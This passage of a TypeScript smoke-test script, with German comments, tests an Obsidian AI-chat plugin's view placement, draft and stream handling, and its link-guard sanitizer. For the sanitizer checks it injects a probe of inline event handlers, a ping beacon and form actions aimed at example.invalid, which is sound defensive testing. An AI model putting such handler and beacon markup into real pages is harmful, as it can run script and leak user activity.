    // 116/117: `activateView` waehlt den Ort ueber `chatPlacement` (`isMobileDevice()`, liest Platform.isMobile). Die Zweitinstanz laeuft am Desktop; die Methode wird fuer den Aufruf an der Instanz auf true gelegt
    // und danach wieder entfernt, statt `emulateMobile` zu rufen (das laedt Obsidian neu). Der Ort wird an der Wurzel des Blatts gelesen: rootSplit = Hauptbereich, rightSplit = Seitenleiste.
    // 118: `markChatHost` setzt okit-chat-host auf den view-content des Chats. 119/120: die CSS-Regel `.is-phone .koda-status:not(.is-checking):not(.is-warning)` im echten Aufloeser von Obsidian.
    const P116 = PUNKTE.find((n) => n.startsWith("116. "))!;
    const P117 = PUNKTE.find((n) => n.startsWith("117. "))!;
    const P118 = PUNKTE.find((n) => n.startsWith("118. "))!;
    const P119 = PUNKTE.find((n) => n.startsWith("119. "))!;
    const P120 = PUNKTE.find((n) => n.startsWith("120. "))!;
    let detail116 = "nicht gelaufen", ok116 = false, detail117 = "nicht gelaufen", ok117 = false, detail118 = "nicht gelaufen", ok118 = false;
    try {
      const ort = await cdp.evaluate<{ mobilTab: string; mobilWieder: string; mobilAnzahl: number; platformGelesen: boolean; desktop: string; desktopAnzahl: number }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const TYP = "koda-agent-view";
        const wo = () => { const l = app.workspace.getLeavesOfType(TYP)[0]; if (!l) return "keins"; const w = l.getRoot(); return w === app.workspace.rootSplit ? "hauptbereich" : w === app.workspace.rightSplit ? "seitenleiste" : "anderswo"; };
        const warte = (ms) => new Promise((r) => setTimeout(r, ms));
        const vorher = p.isMobileDevice();
        app.workspace.detachLeavesOfType(TYP); await warte(400);
        let mobilTab, mobilWieder, mobilAnzahl, desktop, desktopAnzahl;
        try {
          ${attrappe("isMobileDevice", "() => true")}
          await p.activateView(); await warte(600); mobilTab = wo();
          await p.activateView(); await warte(300); mobilWieder = wo(); mobilAnzahl = app.workspace.getLeavesOfType(TYP).length;
        } finally { ${raeumeAttrappe("isMobileDevice")} }
        app.workspace.detachLeavesOfType(TYP); await warte(400);
        await p.activateView(); await warte(600); desktop = wo(); desktopAnzahl = app.workspace.getLeavesOfType(TYP).length;
        return { mobilTab, mobilWieder, mobilAnzahl, platformGelesen: p.isMobileDevice() === vorher && !window.__kodaEcht?.isMobileDevice, desktop, desktopAnzahl };`);
      ok116 = ort.mobilTab === "hauptbereich" && ort.mobilWieder === "hauptbereich" && ort.mobilAnzahl === 1 && ort.platformGelesen;
      detail116 = `Mobilgerät gemeldet: Koda liegt im ${ort.mobilTab} · zweiter Aufruf: ${ort.mobilWieder}, ${ort.mobilAnzahl} Ansicht(en) (soll 1) · Umlegung danach entfernt: ${ort.platformGelesen}`;
      ok117 = ort.desktop === "seitenleiste" && ort.desktopAnzahl === 1;
      detail117 = `Desktop: Koda liegt in der ${ort.desktop}, ${ort.desktopAnzahl} Ansicht(en)`;
      const host = await cdp.evaluate<{ chat: boolean; anzahlChat: number; fremd: boolean | null }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (p.views().length === 0) await p.activateView();
        app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
        await new Promise((r) => setTimeout(r, 400));
        const vc = document.querySelector(".koda-root")?.closest(".view-content");
        const fremd = app.workspace.getLeavesOfType("markdown")[0]?.view?.containerEl?.querySelector(".view-content") ?? null;
        return { chat: !!vc && vc.classList.contains("okit-chat-host"), anzahlChat: document.querySelectorAll(".okit-chat-host").length, fremd: fremd ? fremd.classList.contains("okit-chat-host") : null };`);
      ok118 = host.chat && host.anzahlChat >= 1 && host.fremd !== true;
      detail118 = `view-content des Chats markiert: ${host.chat} · markierte Hosts im Fenster: ${host.anzahlChat} · fremde Markdown-Ansicht markiert: ${host.fremd === null ? "(keine offen)" : String(host.fremd)} (soll nein)`;
    } catch (error) {
      const abbruch = `Abbruch: ${errorMessage(error)}`;
      if (!ok116) detail116 = abbruch;
      if (!ok117) detail117 = abbruch;
      if (!ok118) detail118 = abbruch;
    } finally {
      await cdp.evaluate(`${raeumeAttrappe("isMobileDevice")} return true;`).catch(() => undefined);
    }
    record(P116, ok116, detail116);
    record(P117, ok117, detail117);
    record(P118, ok118, detail118);

    let detail119 = "nicht gelaufen", ok119 = false, detail120 = "nicht gelaufen", ok120 = false;
    try {
      const z = await cdp.evaluate<{ ruhe: string; laeuft: string; warnung: string; tablet: string; desktop: string; da: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (p.views().length === 0) await p.activateView();
        app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
        await new Promise((r) => setTimeout(r, 400));
        const el = document.querySelector(".koda-root .koda-status");
        if (!el) return { da: false, ruhe: "", laeuft: "", warnung: "", tablet: "", desktop: "" };
        const klassen = el.className, versteckt = el.hidden, body = document.body.className;
        const lies = (zustand, bodyKlasse) => {
          el.className = "koda-status " + zustand; el.hidden = false;
          document.body.classList.remove("is-phone", "is-tablet"); if (bodyKlasse) document.body.classList.add(bodyKlasse);
          return getComputedStyle(el).display;
        };
        const r = {
          da: true,
          ruhe: lies("is-ok", "is-phone"), laeuft: lies("is-checking", "is-phone"), warnung: lies("is-warning", "is-phone"),
          tablet: lies("is-ok", "is-tablet"), desktop: lies("is-ok", ""),
        };
        el.className = klassen; el.hidden = versteckt; document.body.className = body;
        return r;`);
      ok119 = z.da && z.ruhe === "none" && z.laeuft !== "none" && z.warnung !== "none" && z.tablet !== "none";
      detail119 = `Handy: ruhend ${z.ruhe} (soll none) · laufende Antwort ${z.laeuft} · Warnung ${z.warnung} (beide sichtbar) · Tablet ruhend ${z.tablet} (soll sichtbar)`;
      ok120 = z.da && z.desktop !== "none";
      detail120 = `ohne is-phone: ruhende Zeile ${z.desktop} (soll sichtbar) — die Regel ist auf das Handy begrenzt`;
    } catch (error) {
      detail119 = `Abbruch: ${errorMessage(error)}`;
      detail120 = detail119;
    }
    record(P119, ok119, detail119);
    record(P120, ok120, detail120);

    // --- 121/122. Die Zeile „Stufenwahl im Chat“ erscheint in Kodas Einstellungen nicht (Kit 0.76.0 blendet sie ohne Wirkung aus; Koda baut den Anfrage-Abschnitt nicht) --------------------
    const P121 = PUNKTE.find((n) => n.startsWith("121. "))!;
    const P122 = PUNKTE.find((n) => n.startsWith("122. "))!;
    let detail121 = "nicht gelaufen", ok121 = false, detail122 = "nicht gelaufen", ok122 = false;
    let settings121: Cdp | null = null;
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (p.views().length === 0) await p.activateView();
        app.setting.open();
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.settingsLayout = "pages";
      app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
        return true;`);
      await new Promise((r) => setTimeout(r, 1200));
      settings121 = await attachTo("settings", port, vault);
      let suche: { stufenwahl: boolean; bekannt: boolean; zeilen: number } | null = null;
      if (settings121 !== null) {
        const namen = await alleZeilennamen(settings121);
        suche = { zeilen: namen.length, stufenwahl: namen.some((n) => /level picker in chat|stufenwahl im chat/i.test(n)), bekannt: namen.some((n) => /suppress thinking|denken unterdr/i.test(n)) };
      }
      ok121 = suche !== null && suche.zeilen >= 5 && !suche.stufenwahl;
      detail121 = suche === null ? "Einstellungen nicht gelesen" : `${suche.zeilen} Zeilen gelesen · „Stufenwahl im Chat“ dabei: ${suche.stufenwahl} (soll nein)`;
      ok122 = suche !== null && suche.bekannt;
      detail122 = suche === null ? "Einstellungen nicht gelesen" : `bekannte Zeile „Suppress thinking“ gefunden: ${suche.bekannt} (soll ja, der Suchlauf kann also finden)`;
    } catch (error) {
      detail121 = `Abbruch: ${errorMessage(error)}`;
      detail122 = detail121;
    } finally {
      settings121?.close();
      await schliesseEinstellungen(cdp).catch(() => undefined);
    }
    record(P121, ok121, detail121);
    record(P122, ok122, detail122);

    // --- 123/124. Ein in der Schublade gespeichertes Blatt wandert am Handy in den Hauptbereich (obsidian-kit 0.77.0 `openChatLeaf`, Welle 30) -------------------------------------------------
    // Das Layout haelt das Blatt ueber Updates hinaus, `existing ?? ...` haette es dort gelassen. Der Chat-Zustand liegt im Plugin (`chatLog`, `session`), nicht im Blatt; geprueft wird, dass er das Schliessen des alten Blatts uebersteht.
    const P123 = PUNKTE.find((n) => n.startsWith("123. "))!;
    const P124 = PUNKTE.find((n) => n.startsWith("124. "))!;
    let detail123 = "nicht gelaufen", ok123 = false, detail124 = "nicht gelaufen", ok124 = false;
    try {
      const w = await cdp.evaluate<{ vorMobil: string; nachMobil: string; anzahl: number; neuesBlatt: boolean; logGleich: boolean; blase: boolean; arbeitGleich: boolean; vorDesk: string; nachDesk: string; deskGleichesBlatt: boolean; deskAnzahl: number }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const TYP = "koda-agent-view";
        const wo = () => { const l = app.workspace.getLeavesOfType(TYP)[0]; if (!l) return "keins"; const r = l.getRoot(); return r === app.workspace.rootSplit ? "hauptbereich" : r === app.workspace.rightSplit ? "seitenleiste" : "anderswo"; };
        const warte = (ms) => new Promise((r) => setTimeout(r, ms));
        const logVorher = p.chatLog.slice();
        const marke = "Frage-vor-dem-Wandern-" + Date.now();
        let r = {};
        try {
          p.chatLog.push({ role: "user", content: marke });
          const logAnzahl = p.chatLog.length, arbeit = JSON.stringify(p.session.arbeit ?? null);
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          const schublade = app.workspace.getRightLeaf(false);
          await schublade.setViewState({ type: TYP, active: true }); await warte(600);
          r.vorMobil = wo();
          const alt = app.workspace.getLeavesOfType(TYP)[0];
          ${attrappe("isMobileDevice", "() => true")}
          await p.activateView(); await warte(800);
          r.nachMobil = wo(); r.anzahl = app.workspace.getLeavesOfType(TYP).length;
          r.neuesBlatt = app.workspace.getLeavesOfType(TYP)[0] !== alt;
          r.logGleich = p.chatLog.length === logAnzahl;
          r.arbeitGleich = JSON.stringify(p.session.arbeit ?? null) === arbeit;
          r.blase = [...document.querySelectorAll(".koda-root .koda-user")].some((e) => e.textContent === marke);
          ${raeumeAttrappe("isMobileDevice")}
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          const s2 = app.workspace.getRightLeaf(false);
          await s2.setViewState({ type: TYP, active: true }); await warte(600);
          r.vorDesk = wo();
          const davor = app.workspace.getLeavesOfType(TYP)[0];
          await p.activateView(); await warte(600);
          r.nachDesk = wo(); r.deskAnzahl = app.workspace.getLeavesOfType(TYP).length; r.deskGleichesBlatt = app.workspace.getLeavesOfType(TYP)[0] === davor;
        } finally {
          ${raeumeAttrappe("isMobileDevice")}
          p.chatLog.length = 0; p.chatLog.push(...logVorher);
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          await p.activateView(); await warte(600);
        }
        return r;`);
      ok123 = w.vorMobil === "seitenleiste" && w.nachMobil === "hauptbereich" && w.anzahl === 1 && w.neuesBlatt && w.logGleich && w.arbeitGleich && w.blase;
      detail123 = `Ausgang: Blatt in der ${w.vorMobil} · nach activateView (Mobilgerät gemeldet): ${w.nachMobil}, ${w.anzahl} Ansicht(en) (soll 1), neues Blatt: ${w.neuesBlatt} · Verlauf unverändert: ${w.logGleich}, Arbeit unverändert: ${w.arbeitGleich}, Frage steht in der neuen Ansicht: ${w.blase}`;
      ok124 = w.vorDesk === "seitenleiste" && w.nachDesk === "seitenleiste" && w.deskAnzahl === 1 && w.deskGleichesBlatt;
      detail124 = `Desktop: Ausgang ${w.vorDesk} · danach ${w.nachDesk}, ${w.deskAnzahl} Ansicht(en), dasselbe Blatt: ${w.deskGleichesBlatt}`;
    } catch (error) {
      detail123 = `Abbruch: ${errorMessage(error)}`;
      detail124 = detail123;
    }
    record(P123, ok123, detail123);
    record(P124, ok124, detail124);

    // --- 133–136. Entwurf und laufende Antwort beim Wandern des Blatts (Welle 33, Task „Blatt wandert mit ungesendetem Eingabetext …“) --------------------------------
    // Das Blatt trägt zwei Zustände, die nicht im Plugin liegen: den Text im Eingabefeld (ein DOM-Knoten der alten Ansicht) und den Strom einer laufenden Antwort (die neue Ansicht legt ihren Bereich erst beim nächsten Stück an).
    // 133/134: Entwurf; 135/136: Lauf gegen einen Stub mit langsamem Strom. Die Plattformfrage wird wie in 123 an der Instanz umgelegt.
    const P133 = PUNKTE.find((n) => n.startsWith("133. "))!;
    const P134 = PUNKTE.find((n) => n.startsWith("134. "))!;
    const P135 = PUNKTE.find((n) => n.startsWith("135. "))!;
    const P136 = PUNKTE.find((n) => n.startsWith("136. "))!;
    let ok133 = false, detail133 = "nicht gelaufen", ok134 = false, detail134 = "nicht gelaufen";
    try {
      const w = await cdp.evaluate<{ vorMobil: string; nachMobil: string; mobilWert: string | null; neuesFeld: boolean; vorDesk: string; nachDesk: string; deskWert: string | null; gleichesFeld: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const TYP = "koda-agent-view";
        const wo = () => { const l = app.workspace.getLeavesOfType(TYP)[0]; if (!l) return "keins"; const r = l.getRoot(); return r === app.workspace.rootSplit ? "hauptbereich" : r === app.workspace.rightSplit ? "seitenleiste" : "anderswo"; };
        const feld = () => app.workspace.getLeavesOfType(TYP)[0]?.view?.containerEl?.querySelector("textarea.koda-input") ?? null;
        const warte = (ms) => new Promise((r) => setTimeout(r, ms));
        const entwurf = "Entwurf-vor-dem-Wandern-" + Date.now();
        let r = {};
        try {
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          await app.workspace.getRightLeaf(false).setViewState({ type: TYP, active: true }); await warte(600);
          r.vorMobil = wo();
          const alt = feld(); alt.value = entwurf; alt.dispatchEvent(new Event("input"));
          ${attrappe("isMobileDevice", "() => true")}
          await p.activateView(); await warte(800);
          ${raeumeAttrappe("isMobileDevice")}
          r.nachMobil = wo(); const neu = feld(); r.mobilWert = neu ? neu.value : null; r.neuesFeld = neu !== alt;
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          await app.workspace.getRightLeaf(false).setViewState({ type: TYP, active: true }); await warte(600);
          r.vorDesk = wo();
          const f2 = feld(); f2.value = entwurf; f2.dispatchEvent(new Event("input"));
          await p.activateView(); await warte(600);
          r.nachDesk = wo(); const f3 = feld(); r.deskWert = f3 ? f3.value : null; r.gleichesFeld = f3 === f2;
        } finally {
          ${raeumeAttrappe("isMobileDevice")}
          app.workspace.detachLeavesOfType(TYP); await warte(400);
          await p.activateView(); await warte(600);
          // Der Entwurf wandert mit dem Blatt: den Rest dieses Punkts aus Feld und Plugin räumen, sonst steht er im nächsten Punkt im Eingabefeld.
          p.draft = ""; const rest = feld(); if (rest) rest.value = "";
          p.setContextQuery("");
        }
        return r;`);
      ok133 = w.vorMobil === "seitenleiste" && w.nachMobil === "hauptbereich" && w.neuesFeld && (w.mobilWert ?? "").startsWith("Entwurf-vor-dem-Wandern-");
      detail133 = `Ausgang ${w.vorMobil} · nach activateView (Mobilgerät gemeldet): ${w.nachMobil}, neues Eingabefeld: ${w.neuesFeld} · Text im neuen Feld: ${w.mobilWert === null ? "kein Feld" : w.mobilWert === "" ? "leer (verloren)" : `„${w.mobilWert}“`}`;
      ok134 = w.vorDesk === "seitenleiste" && w.nachDesk === "seitenleiste" && w.gleichesFeld && (w.deskWert ?? "").startsWith("Entwurf-vor-dem-Wandern-");
      detail134 = `Desktop: Ausgang ${w.vorDesk} · danach ${w.nachDesk}, selbes Feld: ${w.gleichesFeld}, Text: ${w.deskWert === null ? "kein Feld" : w.deskWert === "" ? "leer" : `„${w.deskWert}“`}`;
    } catch (error) {
      detail133 = `Abbruch: ${errorMessage(error)}`;
      detail134 = detail133;
    }
    record(P133, ok133, detail133);
    record(P134, ok134, detail134);

    const STUECKE135 = ["Eins ", "Zwei ", "Drei ", "Vier ", "Fuenf ", "Sechs ", "Sieben ", "Acht"];
    const lauf135 = async (wandern: boolean): Promise<{ ok: boolean; detail: string }> => {
      const stub = await startLlmStub({ models: ["smoke-model"], standard: { stuecke: STUECKE135, takt: 600 } });
      try {
        const r = await cdp.evaluate<{
          vorOrt: string; nachOrt: string; neuesBlatt: boolean;
          imLauf: { stoppSichtbar: boolean; sendenSichtbar: boolean; statusLaeuft: boolean; streamText: string; busy: boolean } | null;
          spaeterText: string; ende: { busy: boolean; sendenSichtbar: boolean; stoppSichtbar: boolean; text: string; logAntwort: string; blasen: number; streamReste: number } | null;
        }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const TYP = "koda-agent-view";
          const warte = (ms) => new Promise((r) => setTimeout(r, ms));
          const wo = () => { const l = app.workspace.getLeavesOfType(TYP)[0]; if (!l) return "keins"; const rt = l.getRoot(); return rt === app.workspace.rootSplit ? "hauptbereich" : rt === app.workspace.rightSplit ? "seitenleiste" : "anderswo"; };
          const ansicht = () => app.workspace.getLeavesOfType(TYP)[0]?.view?.containerEl ?? null;
          const sicht = (e) => { if (!e) return false; const b = e.getBoundingClientRect(); return b.width > 0 && b.height > 0; };
          const vorher = JSON.parse(JSON.stringify(p.settings.endpoints));
          const logVorher = p.chatLog.slice();
          let r = { imLauf: null, ende: null, spaeterText: "" };
          try {
            p.settings.endpoints = [{ url: ${JSON.stringify(stub.url)} }]; await p.saveSettings();
            await p.newChat();
            app.workspace.detachLeavesOfType(TYP); await warte(400);
            await app.workspace.getRightLeaf(false).setViewState({ type: TYP, active: true }); await warte(600);
            r.vorOrt = wo();
            const alt = app.workspace.getLeavesOfType(TYP)[0];
            void p.ask("Smoke-135: bitte langsam antworten.");
            // Warten, bis der Strom in der Ansicht angekommen ist (mindestens ein Stück).
            const t0 = Date.now();
            while (Date.now() - t0 < 8000) { const a = ansicht()?.querySelector(".koda-streaming"); if (a && a.textContent.trim().length > 0) break; await warte(50); }
            if (${wandern ? "true" : "false"}) {
              ${attrappe("isMobileDevice", "() => true")}
              await p.activateView(); await warte(150);
              ${raeumeAttrappe("isMobileDevice")}
            } else { await p.activateView(); await warte(150); }
            r.nachOrt = wo(); r.neuesBlatt = app.workspace.getLeavesOfType(TYP)[0] !== alt;
            const c = ansicht();
            const strom = () => c.querySelector(".koda-streaming")?.textContent.trim() ?? "";
            r.imLauf = {
              stoppSichtbar: sicht(c.querySelector(".koda-stop")), sendenSichtbar: sicht(c.querySelector(".koda-send")),
              statusLaeuft: !!c.querySelector(".koda-status.is-checking") && sicht(c.querySelector(".koda-status")),
              streamText: strom(), busy: p.busy,
            };
            const t1 = Date.now();
            while (Date.now() - t1 < 4000) { if (strom().length > r.imLauf.streamText.length) break; await warte(50); }
            r.spaeterText = strom();
            const t2 = Date.now();
            while (p.busy && Date.now() - t2 < 20000) await warte(100);
            await warte(500);
            const c2 = ansicht();
            const letzte = [...c2.querySelectorAll(".koda-assistant:not(.koda-placeholder)")].pop();
            const logA = [...p.chatLog].reverse().find((e) => e && e.role === "assistant");
            r.ende = {
              busy: p.busy, sendenSichtbar: sicht(c2.querySelector(".koda-send")), stoppSichtbar: sicht(c2.querySelector(".koda-stop")),
              text: letzte ? letzte.textContent.trim() : "", logAntwort: logA ? String(logA.content) : "",
              blasen: c2.querySelectorAll(".koda-assistant:not(.koda-placeholder)").length, streamReste: c2.querySelectorAll(".koda-streaming").length,
            };
          } finally {
            ${raeumeAttrappe("isMobileDevice")}
            p.settings.endpoints = vorher; await p.saveSettings();
            await p.newChat(); p.chatLog.length = 0; p.chatLog.push(...logVorher);
            app.workspace.detachLeavesOfType(TYP); await warte(400);
            await p.activateView(); await warte(600);
          }
          return r;`);
        const ganz = STUECKE135.join("");
        const lauf = r.imLauf, ende = r.ende;
        const endeOk = ende !== null && !ende.busy && ende.sendenSichtbar && !ende.stoppSichtbar && ende.text === ganz.trim() && ende.logAntwort === ganz && ende.blasen === 1 && ende.streamReste === 0;
        const laufDetail = lauf === null ? "keine Messung im Lauf"
          : `im Lauf: Stopp ${lauf.stoppSichtbar ? "sichtbar" : "unsichtbar"}, Senden ${lauf.sendenSichtbar ? "sichtbar" : "unsichtbar"}, Statuszeile ${lauf.statusLaeuft ? "zeigt den Lauf" : "zeigt keinen Lauf"}, Strom „${lauf.streamText}“ → später „${r.spaeterText}“`;
        const endeDetail = ende === null ? "kein Ende gemessen"
          : `Ende: busy ${ende.busy}, Senden ${ende.sendenSichtbar ? "sichtbar" : "unsichtbar"}, Stopp ${ende.stoppSichtbar ? "sichtbar" : "unsichtbar"}, ${ende.blasen} Antwortblase(n), Strom-Reste ${ende.streamReste}, Text ${ende.text === ganz.trim() ? "vollständig" : `„${ende.text}“`}, Verlauf ${ende.logAntwort === ganz ? "vollständig" : `„${ende.logAntwort}“`}`;
        const ortOk = wandern ? r.vorOrt === "seitenleiste" && r.nachOrt === "hauptbereich" && r.neuesBlatt : r.nachOrt === "seitenleiste" && !r.neuesBlatt;
        const laufOk = lauf !== null && lauf.busy && lauf.stoppSichtbar && !lauf.sendenSichtbar && lauf.statusLaeuft && lauf.streamText.startsWith(STUECKE135[0]!.trim()) && r.spaeterText.length > lauf.streamText.length;   // das Davor steht sofort in der neuen Ansicht (Puffer des Plugins), nicht erst ab dem naechsten Stueck
        return { ok: ortOk && (wandern ? laufOk : true) && endeOk, detail: `Ort: ${r.vorOrt} → ${r.nachOrt}, neues Blatt: ${r.neuesBlatt} · ${laufDetail} · ${endeDetail}` };
      } finally {
        await stub.stop();
      }
    };
    let ok135 = false, detail135 = "nicht gelaufen", ok136 = false, detail136 = "nicht gelaufen";
    try {
      const a = await lauf135(true);
      ok135 = a.ok; detail135 = a.detail;
    } catch (error) {
      detail135 = `Abbruch: ${errorMessage(error)}`;
    }
    try {
      const b = await lauf135(false);
      ok136 = b.ok; detail136 = b.detail;
    } catch (error) {
      detail136 = `Abbruch: ${errorMessage(error)}`;
    }
    record(P135, ok135, detail135);
    record(P136, ok136, detail136);

    // --- 137/138. Linkschutz-Härtung (Welle 34, Linie Linkschutz; code-kit 0.68.0 link-guard/remote-resources/safe-markdown, obsidian-kit 0.88.0 dom-guard) -----------------
    // Modelltext erreicht den Wächter im Normalfall nie: `neutralizeModelMarkdown` maskiert `<` vor dem Parser. Der Wächter ist das Netz dahinter, und gemessen wird das Netz, am echten Fenster:
    // rohes HTML wird per `innerHTML` (kein Obsidian-Sanitizer) in den Bereich gesetzt, den ein Beobachter bewacht. Koda hat zwei Wege: den Strom (`createStableWriter`, Beobachter lebt bis zum
    // Ende der Antwort; 137) und den Verlauf-Neurender (`renderMarkdownGuarded` über `renderMarkdownInto`, Beobachter lebt bis zum Ende des Renderns plus Schlussdurchgang; 138).
    // Gegenprobe in beiden: dasselbe HTML außerhalb eines Beobachters muss alle Marker behalten, sonst wäre „gekappt“ nichts wert.
    const P137 = PUNKTE.find((n) => n.startsWith("137. "))!;
    const P138 = PUNKTE.find((n) => n.startsWith("138. "))!;
    const HTML_MARKER = "__kodaOnMarker";
    const HTML_PROBE = [
      `<a href="https://example.org/ok" onclick="window.${HTML_MARKER} = 1" ping="https://example.invalid/ping">h-ok</a>`,
      `<p onmouseover="window.${HTML_MARKER} = 2">h-p</p>`,
      '<form action="https://example.invalid/form"><button formaction="https://example.invalid/fa">h-form</button></form>',
      '<button form="kf" commandfor="kd" popovertarget="kd" command="show-modal" popovertargetaction="show">h-ref</button><label for="kc">h-label</label>',
    ].join("");
    // Zaehlt die Marker unter `root`; als JS-Text in die Auswertung im Fenster eingesetzt.
    const ZAEHLE = `
      const zaehle = (root) => {
        const all = Array.from(root.querySelectorAll("*"));
        const anker = all.find((e) => e.localName === "a" && e.textContent === "h-ok");
        const mit = (...n) => all.filter((e) => n.some((x) => e.hasAttribute(x))).length;
        return {
          anker: anker ? { h: anker.getAttribute("href"), attrs: anker.getAttributeNames().filter((n) => n.startsWith("on") || n === "ping") } : null,
          forms: all.filter((e) => e.localName === "form").length,
          formaction: mit("formaction"),
          on: all.filter((e) => e.getAttributeNames().some((n) => n.startsWith("on"))).length,
          ping: mit("ping"),
          seite: all.reduce((n, e) => n + ["form", "commandfor", "command", "popovertarget", "popovertargetaction"].filter((x) => e.hasAttribute(x)).length + (e.localName === "label" && e.hasAttribute("for") ? 1 : 0), 0),
        };
      };`;
    type Zahl137 = { anker: { h: string | null; attrs: string[] } | null; forms: number; formaction: number; on: number; ping: number; seite: number };
    const gegenWirkt137 = (g: Zahl137): boolean => g.forms >= 1 && g.formaction >= 1 && g.on >= 2 && g.ping >= 1 && g.seite >= 6 && g.anker !== null && g.anker.attrs.length >= 2;
    const gegenText137 = (g: Zahl137): string => `form ${g.forms}, formaction ${g.formaction}, on* ${g.on}, ping ${g.ping}, Seitenbezug-Attribute ${g.seite}, Anker-Attribute [${g.anker?.attrs.join(",")}]`;
    const auswertung137 = (m: Zahl137, marker: string): { ok: boolean; text: string } => ({
      ok: m.anker !== null && m.anker.h === "https://example.org/ok" && m.anker.attrs.length === 0 && m.forms === 0 && m.formaction === 0 && m.on === 0 && m.ping === 0 && m.seite === 0 && marker === "undefined",
      text: `https-Anker ${m.anker ? `da, href ${String(m.anker.h)}, on*/ping [${m.anker.attrs.join(",")}]` : "FEHLT"} · form ${m.forms} · formaction ${m.formaction} · on* ${m.on} · ping ${m.ping} · Seitenbezug-Attribute (form/commandfor/command/popovertarget/popovertargetaction/label-for) ${m.seite} · Marker ${marker} (verlangt: undefined)`,
    });
    // 137: Strom.
    {
      const stub = await startLlmStub({ models: ["smoke-model"], standard: { stuecke: Array.from({ length: 12 }, (_, i) => `Stueck ${i + 1} laeuft, bitte warten. `), takt: 500 } });
      try {
        const d = await cdp.evaluate<{ laeuft: boolean; laeuftNoch: boolean; gegen: Zahl137; mess: Zahl137; marker: string } | null>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const TYP = "koda-agent-view";
          const warte = (ms) => new Promise((r) => setTimeout(r, ms));
          const vorher = JSON.parse(JSON.stringify(p.settings.endpoints));
          const logVorher = p.chatLog.slice();
          delete window.${HTML_MARKER};
          let r = null;
          try {
            p.settings.endpoints = [{ url: ${JSON.stringify(stub.url)} }]; await p.saveSettings();
            await p.newChat();
            void p.ask("Smoke-137: bitte langsam antworten.");
            const t0 = Date.now(); let body = null;
            while (Date.now() - t0 < 10000) { body = document.querySelector(".koda-streaming .okit-stream-body"); if (body && body.textContent.trim().length > 0) break; body = null; await warte(50); }
            if (!body) return null;
            ${ZAEHLE}
            const laeuft = p.busy;
            const aussen = document.body.createDiv();
            aussen.innerHTML = ${JSON.stringify(HTML_PROBE)};
            const gegen = zaehle(aussen);
            const innen = body.createDiv({ cls: "sa-p137-probe" });
            innen.innerHTML = ${JSON.stringify(HTML_PROBE)};
            await warte(800);
            const mess = zaehle(innen);
            const laeuftNoch = p.busy;
            innen.remove(); aussen.remove();
            r = { laeuft, laeuftNoch, gegen, mess, marker: String(window.${HTML_MARKER}) };
          } finally {
            const t1 = Date.now(); while (p.busy && Date.now() - t1 < 20000) await warte(100);
            p.settings.endpoints = vorher; await p.saveSettings();
            await p.newChat(); p.chatLog.length = 0; p.chatLog.push(...logVorher);
          }
          return r;`);
        if (d === null) unmeasured(P137, "kein Antwortbereich im laufenden Strom gefunden (nach 10 s)");
        // Gueltig nur, wenn der Strom waehrend der ganzen Probe lief: danach ist der Beobachter getrennt, „nicht gekappt“ waere kein Befund ueber den Waechter.
        else if (!d.laeuft || !d.laeuftNoch) unmeasured(P137, `der Strom lief nicht waehrend der Probe (Beginn ${String(d.laeuft)}, Ende ${String(d.laeuftNoch)}): der Beobachter war nicht angehaengt`);
        else if (!gegenWirkt137(d.gegen)) unmeasured(P137, `die Gegenprobe ausserhalb des Beobachters behielt nicht alle Marker (${gegenText137(d.gegen)}): „gekappt“ waere ohne sie nichts wert`);
        else { const a = auswertung137(d.mess, d.marker); record(P137, a.ok, `im Antwortbereich (Strom lief): ${a.text} · Gegenprobe ausserhalb: ${gegenText137(d.gegen)} (alle verlangt: Marker da)`); }
      } catch (error) {
        unmeasured(P137, `Abbruch: ${errorMessage(error)}`);
      } finally {
        await stub.stop();
      }
    }
    // 138: Verlauf-Weg. `renderMarkdownInto` ist privat, am laufenden Objekt aber erreichbar; der Aufruf haengt den Beobachter synchron an, das HTML kommt direkt danach in den Container.
    try {
      const d = await cdp.evaluate<{ schnittstelle: boolean; imContainer: boolean; gegen: Zahl137; mess: Zahl137; marker: string } | null>(`
        const v = app.workspace.getLeavesOfType("koda-agent-view")[0]?.view;
        if (!v || typeof v.renderMarkdownInto !== "function") return { schnittstelle: false };
        delete window.${HTML_MARKER};
        ${ZAEHLE}
        const aussen = document.body.createDiv();
        aussen.innerHTML = ${JSON.stringify(HTML_PROBE)};
        const gegen = zaehle(aussen);
        const el = document.body.createDiv({ cls: "markdown-rendered" });
        const fertig = v.renderMarkdownInto(el, "Probe fuer den Verlauf-Weg.");
        const innen = el.createDiv({ cls: "sa-p138-probe" });
        innen.innerHTML = ${JSON.stringify(HTML_PROBE)};
        await fertig;
        await new Promise((r) => setTimeout(r, 300));
        const imContainer = innen.isConnected && el.contains(innen);
        const mess = zaehle(innen);
        const marker = String(window.${HTML_MARKER});
        innen.remove(); el.remove(); aussen.remove();
        return { schnittstelle: true, imContainer, gegen, mess, marker };`);
      if (d === null || !d.schnittstelle) unmeasured(P138, "keine Ansicht oder renderMarkdownInto nicht erreichbar");
      else if (!d.imContainer) unmeasured(P138, "der Renderer hat die eingesetzte Probe aus dem Container entfernt: der Wächter hat sie nie gesehen");
      else if (!gegenWirkt137(d.gegen)) unmeasured(P138, `die Gegenprobe ausserhalb des Beobachters behielt nicht alle Marker (${gegenText137(d.gegen)}): „gekappt“ waere ohne sie nichts wert`);
